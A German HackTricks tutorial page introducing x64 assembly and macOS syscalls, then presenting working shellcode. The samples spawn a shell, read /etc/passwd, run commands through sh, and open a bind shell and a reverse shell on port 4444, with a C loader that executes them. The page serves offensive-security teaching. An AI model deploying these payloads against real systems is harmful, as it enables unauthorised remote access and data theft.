# <span class="translation-source-anchor" id="introduction-to-x64"></span>Einführung in x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Einführung in x64**

x64, auch bekannt als x86-64 oder AMD64, ist die 64-Bit-Erweiterung der x86-Befehlssatzarchitektur. Sie ist weiterhin in Desktop- und Servercomputern weit verbreitet und die Architektur von Intel-basierten Macs; Macs mit Apple-Chips verwenden stattdessen arm64. Intels Architekturhandbücher definieren die Register, den Befehlssatz und die Betriebsmodi, die im Folgenden zusammengefasst werden. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Register**

x64 baut auf der x86-Architektur auf und verfügt über **16 Allzweckregister** mit den Bezeichnungen `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` und `r8` bis `r15`. Jedes dieser Register kann einen **64-Bit** -Wert (8 Byte) speichern. Diese Register verfügen außerdem über 32-Bit-, 16-Bit- und 8-Bit-Teilregister, die der Kompatibilität und bestimmten Aufgaben dienen.

1. **`rax`** – Traditionell für **Rückgabewerte** von Funktionen verwendet.
2. **`rbx`** – Häufig als **Basisregister** für Speicheroperationen verwendet.
3. **`rcx`** – Wird üblicherweise als **Schleifenzähler** verwendet.
4. **`rdx`** – Wird für verschiedene Zwecke verwendet, unter anderem für erweiterte arithmetische Operationen.
5. **`rbp`** – **Basiszeiger** des Stackframes.
6. **`rsp`** – **Stackzeiger**, der die oberste Position des Stacks angibt.
7. **`rsi`** und **`rdi`** – Werden bei Zeichenketten-/Speicheroperationen als **Quell-** und **Zielindizes** verwendet.
8. **`r8`** bis **`r15`** – Zusätzliche, mit x64 eingeführte Allzweckregister.

### <span class="translation-source-anchor" id="calling-convention"></span>**Aufrufkonvention**

Die x64-Aufrufkonvention unterscheidet sich je nach Betriebssystem. Zum Beispiel:

- **Windows**: Die ersten **vier Parameter** werden in den Registern **`rcx`**, **`rdx`**, **`r8`** und **`r9`** übergeben. Weitere Parameter werden auf den Stack gelegt. Der Rückgabewert befindet sich in **`rax`**.
- **System V (häufig in UNIX-ähnlichen Systemen verwendet)**: Die ersten **sechs Ganzzahl- oder Zeigerparameter** werden in den Registern **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, und **`r9`** übergeben. Der Rückgabewert befindet sich ebenfalls in **`rax`**.

Hat die Funktion mehr als sechs Eingabeparameter, werden die **übrigen auf dem Stack übergeben**. **RSP**, der Stackzeiger, muss **an einer 16-Byte-Grenze ausgerichtet** sein. Das bedeutet, dass die Adresse, auf die er zeigt, vor jedem Aufruf durch 16 teilbar sein muss. Das bedeutet, dass wir normalerweise sicherstellen müssen, dass RSP in unserem Shellcode korrekt ausgerichtet ist, bevor wir einen Funktionsaufruf tätigen. In der Praxis funktionieren Systemaufrufe jedoch oft auch dann, wenn diese Voraussetzung nicht erfüllt ist.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Aufrufkonvention in Swift

Swift hat eine eigene **Aufrufkonvention**, die sich unter [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64) finden lässt

### <span class="translation-source-anchor" id="common-instructions"></span>**Gängige Befehle**

x64-Befehle bieten eine umfangreiche Auswahl, sind mit älteren x86-Befehlen kompatibel und führen zugleich neue ein.

- **`mov`**: Einen Wert von einem **Register** oder einem **Speicherort** an einen anderen **verschieben** .
  - Beispiel: `mov rax, rbx` — Verschiebt den Wert von `rbx` nach `rax`.
- **`push`** und **`pop`**: Werte auf den **Stack** legen oder von dort entfernen.
  - Beispiel: `push rax` — Legt den Wert in `rax` auf dem Stack ab.
  - Beispiel: `pop rax` — Entfernt den obersten Wert vom Stack und legt ihn in `rax` ab.
- **`add`** und **`sub`**: Operationen zur **Addition** und **Subtraktion** .
  - Beispiel: `add rax, rcx` — Addiert die Werte in `rax` und `rcx` und speichert das Ergebnis in `rax`.
- **`mul`** und **`div`**: Operationen zur **Multiplikation** und **Division** . Hinweis: Für diese Befehle gelten besondere Regeln zur Verwendung der Operanden.
- **`call`** und **`ret`**: Dienen dazu, **Funktionen aufzurufen** und **aus ihnen zurückzukehren**.
- **`int`**: Wird ausgelöst, um einen Software-**Interrupt** aufzurufen. Beispielsweise wurde `int 0x80` unter 32-Bit-x86-Linux für Systemaufrufe verwendet.
- **`cmp`**: **Vergleicht** zwei Werte und setzt anhand des Ergebnisses die Flags der CPU.
  - Beispiel: `cmp rax, rdx` — Vergleicht `rax` mit `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: **Bedingte Sprungbefehle** , die den Kontrollfluss anhand der Ergebnisse eines vorherigen `cmp`- oder Test-Befehls ändern.
  - Beispiel: Auf einen Befehl `cmp rax, rdx` folgt `je label` — Springt zu `label`, wenn `rax` gleich `rdx` ist.
- **`syscall`**: Wird auf einigen x64-Systemen (wie modernen Unix-Systemen) für **Systemaufrufe** verwendet.
- **`sysenter`**: Ein optimierter Befehl für **Systemaufrufe** auf einigen Plattformen.

### <span class="translation-source-anchor" id="function-prologue"></span>**Funktionsprolog**

1. **Den alten Basiszeiger auf den Stack legen**: `push rbp` (speichert den Basiszeiger des Aufrufers)
2. **Den aktuellen Stackzeiger in den Basiszeiger verschieben**: `mov rbp, rsp` (richtet den neuen Basiszeiger für die aktuelle Funktion ein)
3. **Platz auf dem Stack für lokale Variablen reservieren**: `sub rsp, <size>` (wobei `<size>` die benötigte Anzahl an Bytes ist)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Funktions-Epilog**

1. **Den aktuellen Basiszeiger in den Stackzeiger verschieben**: `mov rsp, rbp` (gibt den Speicherplatz lokaler Variablen frei)
2. **Den alten Basiszeiger vom Stack holen**: `pop rbp` (stellt den Basiszeiger des Aufrufers wieder her)
3. **Zurückkehren**: `ret` (gibt die Kontrolle an den Aufrufer zurück)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>Systemaufrufe

Es gibt verschiedene Klassen von Systemaufrufen; [**hier findest du sie**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Die Nummer jedes Systemaufrufs findest du dann [**unter dieser URL**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Um also den Systemaufruf `open` (**5**) aus der **Unix-/BSD-Klasse** aufzurufen, musst du Folgendes hinzufügen: `0x2000000`

Die Systemaufrufnummer für den Aufruf von open wäre also `0x2000005`

### Shellcodes

Kompilieren:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Bytes extrahieren:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>C-Code zum Testen des Shellcodes</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

Die folgenden Minimalbeispiele rufen `execve` gemäß der macOS-x86-64-Systemaufrufkonvention auf:

Die entsprechende ARM64-Implementierung und den ursprünglichen Shellcode findest du auf der [ARM64-Seite zu grundlegender Assemblerprogrammierung](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Mit cat lesen

Ziel ist die Ausführung von `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`; das zweite Argument (x1) ist also ein Parameter-Array (das im Speicher einem Stack mit den Adressen entspricht).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Befehl mit sh aufrufen

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### Bind-Shell

Bind-Shell von [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) auf **Port 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### Reverse-Shell

Reverse-Shell von [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Reverse-Shell zu **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Intel – Intel 64 and IA-32 Architectures Software Developer Manuals](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm – macOS TCP 4444 Bind Shell (Null-Free) Shellcode](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm – macOS 127.0.0.1:4444 Reverse Shell Shellcode](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
